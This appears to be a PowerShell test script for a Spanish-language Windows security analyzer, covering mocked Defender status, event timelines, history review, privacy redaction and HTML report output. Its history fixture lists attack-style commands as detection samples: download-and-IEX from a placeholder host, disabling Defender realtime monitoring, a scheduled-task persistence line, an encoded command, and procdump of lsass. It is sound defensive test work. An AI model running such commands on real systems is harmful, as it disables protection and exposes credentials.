$ErrorActionPreference = "Stop"
$root = Split-Path -Parent $PSScriptRoot
. (Join-Path $root "modulo0_p1.ps1")

function Get-MpComputerStatus {
    if ($script:denyDefender) { throw "Access denied fixture" }
    return $script:mockDefenderStatus
}
function Get-MpPreference {
    if ($script:denyDefender) { throw "Access denied fixture" }
    return $script:mockDefenderPreferences
}
function Get-MpThreatDetection {
    if ($script:denyDefender) { throw "Access denied fixture" }
    return $script:mockDefenderDetections
}
function Get-WinEvent {
    [CmdletBinding()]
    param(
        [string]$ListLog,
        [hashtable]$FilterHashtable,
        [int]$MaxEvents
    )
    if ($PSBoundParameters.ContainsKey("ListLog")) {
        return [PSCustomObject]@{ LogName = $ListLog }
    }
    return @($script:mockEvents[$FilterHashtable.LogName])
}

$script:denyDefender = $false
$now = Get-Date
$script:mockDefenderStatus = [PSCustomObject]@{
    AntivirusEnabled = $true
    RealTimeProtectionEnabled = $false
    AntispywareEnabled = $true
    AntivirusSignatureVersion = "1.2.3.4"
    AntivirusSignatureLastUpdated = $now.AddDays(-8)
}
$script:mockDefenderPreferences = [PSCustomObject]@{
    ExclusionPath = @("C:\Fixture\Excluded")
    ExclusionProcess = @("fixture.exe")
    ExclusionExtension = @(".fixture")
}
$script:mockDefenderDetections = @(
    [PSCustomObject]@{
        InitialDetectionTime = $now.AddDays(-1)
        ThreatID = 123
        ThreatName = "FixtureThreat"
        ActionSuccess = $false
        Resources = @("C:\Fixture\sample.bin")
    },
    [PSCustomObject]@{
        InitialDetectionTime = $now.AddDays(-10)
        ThreatID = 456
        ThreatName = "OldFixtureThreat"
        ActionSuccess = $true
        Resources = @()
    }
)

$script:mockEvents = @{
    "Microsoft-Windows-PowerShell/Operational" = @(
        [PSCustomObject]@{ TimeCreated = $now.AddHours(-2); ProviderName = "PowerShell"; Id = 4104; UserId = "S-1-5-21-1" }
    )
    "Microsoft-Windows-TaskScheduler/Operational" = @(
        [PSCustomObject]@{ TimeCreated = $now.AddHours(-1); ProviderName = "TaskScheduler"; Id = 100; UserId = "S-1-5-21-1" }
    )
    "System" = @(
        [PSCustomObject]@{
            TimeCreated = $now.AddHours(-3); ProviderName = "Service Control Manager"; Id = 7045; UserId = $null
            Properties = @([PSCustomObject]@{ Value = "FixtureService" })
        }
    )
    "Microsoft-Windows-Windows Defender/Operational" = @(
        [PSCustomObject]@{ TimeCreated = $now.AddHours(-4); ProviderName = "Windows Defender"; Id = 1116; UserId = "S-1-5-21-1" }
    )
    "Security" = @()
}

$temp = Join-Path ([IO.Path]::GetTempPath()) ("SecurityAnalyzer-P1-" + [Guid]::NewGuid())
New-Item -ItemType Directory -Path $temp | Out-Null
try {
    $days = Get-AnalyzerBoundedSetting -Name "SECURITY_ANALYZER_EVENT_DAYS" -Default 7 -Minimum 1 -Maximum 30
    if ($days.Value -ne 7 -or -not $days.Valid) { throw "El valor predeterminado de la ventana no es 7 dias." }
    $env:SECURITY_ANALYZER_EVENT_DAYS = "999"
    $invalidDays = Get-AnalyzerBoundedSetting -Name "SECURITY_ANALYZER_EVENT_DAYS" -Default 7 -Minimum 1 -Maximum 30
    if ($invalidDays.Value -ne 7 -or $invalidDays.Valid) { throw "No se valido el limite temporal." }
    $env:SECURITY_ANALYZER_EVENT_DAYS = "999999999999999999999999999999999999"
    $overflowDays = Get-AnalyzerBoundedSetting -Name "SECURITY_ANALYZER_EVENT_DAYS" -Default 7 -Minimum 1 -Maximum 30
    if ($overflowDays.Value -ne 7 -or $overflowDays.Valid) { throw "Un limite fuera del rango de Int32 no se rechazo correctamente." }
    Remove-Item Env:\SECURITY_ANALYZER_EVENT_DAYS

    $defaultPrivacy = Get-AnalyzerPrivacyMode
    if (-not $defaultPrivacy.Enabled -or -not $defaultPrivacy.Valid) { throw "La privacidad no esta activa por defecto." }

    $historyLines = @(
        "Get-Process",
        "Write-Output 'DownloadString'",
        "Invoke-WebRequest https://example.invalid/payload",
        "IEX `$payload",
        "Set-MpPreference -DisableRealtimeMonitoring `$true",
        "schtasks /create /tn Fixture /tr fixture.exe",
        "powershell.exe -EncodedCommand ZgA=",
        "procdump.exe -ma lsass.exe dump.bin",
        "Write-Output api_key=SECRET_CANARY_123"
    )
    $privateReview = Get-PowerShellHistoryReview -Lines $historyLines -Source "fixture" `
        -User "test-user" -LastN 8 -PrivacyEnabled $true
    if ($privateReview.LinesAnalyzed -ne 8) { throw "No se limito el historial a N lineas." }
    if ($privateReview.RawLines.Count -ne 0) { throw "El modo privacidad incluyo contenido crudo." }
    $categories = @($privateReview.Indicators | ForEach-Object { $_.Category })
    foreach ($requiredCategory in @(
        "Descarga y ejecucion en memoria",
        "Cambio de configuracion de Defender",
        "Persistencia configurada",
        "Comando PowerShell codificado",
        "Acceso a material de credenciales"
    )) {
        if ($categories -notcontains $requiredCategory) { throw "No se detecto el patron combinado: $requiredCategory" }
    }
    if ($privateReview.Indicators | Where-Object { $_.Category -eq "Descarga y ejecucion en memoria" -and $_.Lines.Count -eq 1 }) {
        throw "Una palabra aislada produjo un indicador de descarga/ejecucion."
    }
    if (($privateReview | ConvertTo-Json -Depth 8) -match "SECRET_CANARY_123") {
        throw "El modo privacidad expuso el contenido del historial."
    }
    $explicitReview = Get-PowerShellHistoryReview -Lines $historyLines -Source "fixture" `
        -User "test-user" -LastN 20 -PrivacyEnabled $false
    if (($explicitReview.RawLines.Text -join "`n") -match "SECRET_CANARY_123") {
        throw "La redaccion basica no elimino el secreto de prueba."
    }
    if ($explicitReview.RawLines.Count -ne $historyLines.Count) { throw "El modo opt-out no incluyo las lineas esperadas." }

    $since = $now.AddDays(-7)
    $script:mockDefenderStatus.RealTimeProtectionEnabled = $true
    $activeDefender = Get-DefenderAssessment -Since $since
    if ($activeDefender.RealTimeProtectionEnabled -ne $true) { throw "No se preservo el estado activo de proteccion." }
    $script:mockDefenderStatus.RealTimeProtectionEnabled = $false
    $defender = Get-DefenderAssessment -Since $since
    if ($defender.RealTimeProtectionEnabled -ne $false) { throw "No se preservo el estado de proteccion inactiva." }
    if ($defender.SignatureAgeDays -lt 7) { throw "No se calculo la antiguedad de firmas." }
    if ($defender.Exclusions.Paths -notcontains "C:\Fixture\Excluded") { throw "No se conservaron las exclusiones." }
    if ($defender.Detections.Items.Count -ne 1 -or $defender.Detections.Items[0].ThreatId -ne "123") {
        throw "No se filtraron las detecciones a la ventana temporal."
    }
    $script:denyDefender = $true
    $inaccessibleDefender = Get-DefenderAssessment -Since $since
    if ($inaccessibleDefender.Status -ne "parcial" -or $inaccessibleDefender.RealTimeProtectionEnabled -ne $null) {
        throw "El error de permisos se presento como estado disponible."
    }

    $timeline = Get-SecurityEventTimeline -Since $since -MaximumEvents 10
    if ($timeline.Events.Count -ne 4) { throw "No se recogieron las fuentes de eventos del fixture." }
    if (($timeline.Events | Where-Object { $_.EventId -eq 7045 }).Subject -ne "FixtureService") {
        throw "No se extrajo el nombre normalizado del servicio para la correlacion P2."
    }
    $orderedTimes = @($timeline.Events | ForEach-Object { [datetime]$_.Timestamp })
    if ($orderedTimes[0] -gt $orderedTimes[1] -or $orderedTimes[1] -gt $orderedTimes[2]) {
        throw "Los eventos no quedaron en orden cronologico."
    }
    $securitySource = $timeline.Sources | Where-Object { $_.Channel -eq "Security" }
    if ($securitySource.Status -ne "sin eventos" -or $securitySource.Detail -notmatch "auditoria|retencion") {
        throw "La ausencia de 4688 no se explico como auditoria/retencion no confirmada."
    }

    $reportDir = Join-Path $temp "report"
    New-Item -ItemType Directory -Path $reportDir | Out-Null
    @("SCORE=0", "ALERTAS=0") | Set-Content (Join-Path $reportDir "score.txt")
    "Fixture modulo 1" | Set-Content (Join-Path $reportDir "modulo1_base.txt")
    "Fixture modulo 2" | Set-Content (Join-Path $reportDir "modulo2_profundo.txt")
    "API Key no configurada" | Set-Content (Join-Path $reportDir "modulo3_virustotal.txt")
    "VIRUSTOTAL: NO EJECUTADO (sin API Key)" | Set-Content (Join-Path $reportDir "virustotal_resultados.txt")
    $defender | ConvertTo-Json -Depth 8 | Set-Content (Join-Path $reportDir "defender_estado.json")
    [PSCustomObject]@{ Since = $timeline.Since; MaximumEvents = 10; Sources = $timeline.Sources } |
        ConvertTo-Json -Depth 6 | Set-Content (Join-Path $reportDir "eventos_estado.json")
    foreach ($event in $timeline.Events) {
        $event | ConvertTo-Json -Compress -Depth 4 | Add-Content (Join-Path $reportDir "eventos_cronologia.jsonl")
    }
    [PSCustomObject]@{ PrivacyMode = $true; LastN = 50; Sources = @($privateReview) } |
        ConvertTo-Json -Depth 8 | Set-Content (Join-Path $reportDir "historial_ps_resumen.json")
    $htmlPath = Join-Path $reportDir "reporte.html"
    & (Join-Path $root "modulo4_html.ps1") -OutDir $reportDir `
        -ScoreFile (Join-Path $reportDir "score.txt") -HtmlOut $htmlPath
    $html = Get-Content -LiteralPath $htmlPath -Raw
    foreach ($expected in @(
        "Microsoft Defender",
        "Proteccion en tiempo real",
        "C:\Fixture\Excluded",
        ("Cronolog" + [char]0x00ED + "a de eventos del equipo"),
        "Historial de PowerShell",
        "Acceso a material de credenciales"
    )) {
        if ($html -notmatch [regex]::Escape($expected)) { throw "El HTML no muestra el dato P1: $expected" }
    }
    if ($html -match "SECRET_CANARY_123") { throw "El HTML expuso contenido privado del historial." }
    $firstEventIndex = $html.IndexOf([System.Web.HttpUtility]::HtmlEncode([string]$timeline.Events[0].Timestamp))
    $secondEventIndex = $html.IndexOf([System.Web.HttpUtility]::HtmlEncode([string]$timeline.Events[1].Timestamp))
    if ($firstEventIndex -lt 0 -or $secondEventIndex -lt 0 -or $firstEventIndex -gt $secondEventIndex) {
        throw "La cronologia HTML no esta ordenada cronologicamente."
    }

    Write-Host "P1 Defender, timeline, history and privacy fixtures OK"
} finally {
    Remove-Item -LiteralPath $temp -Recurse -Force
    Remove-Item Env:\SECURITY_ANALYZER_EVENT_DAYS -ErrorAction SilentlyContinue
}
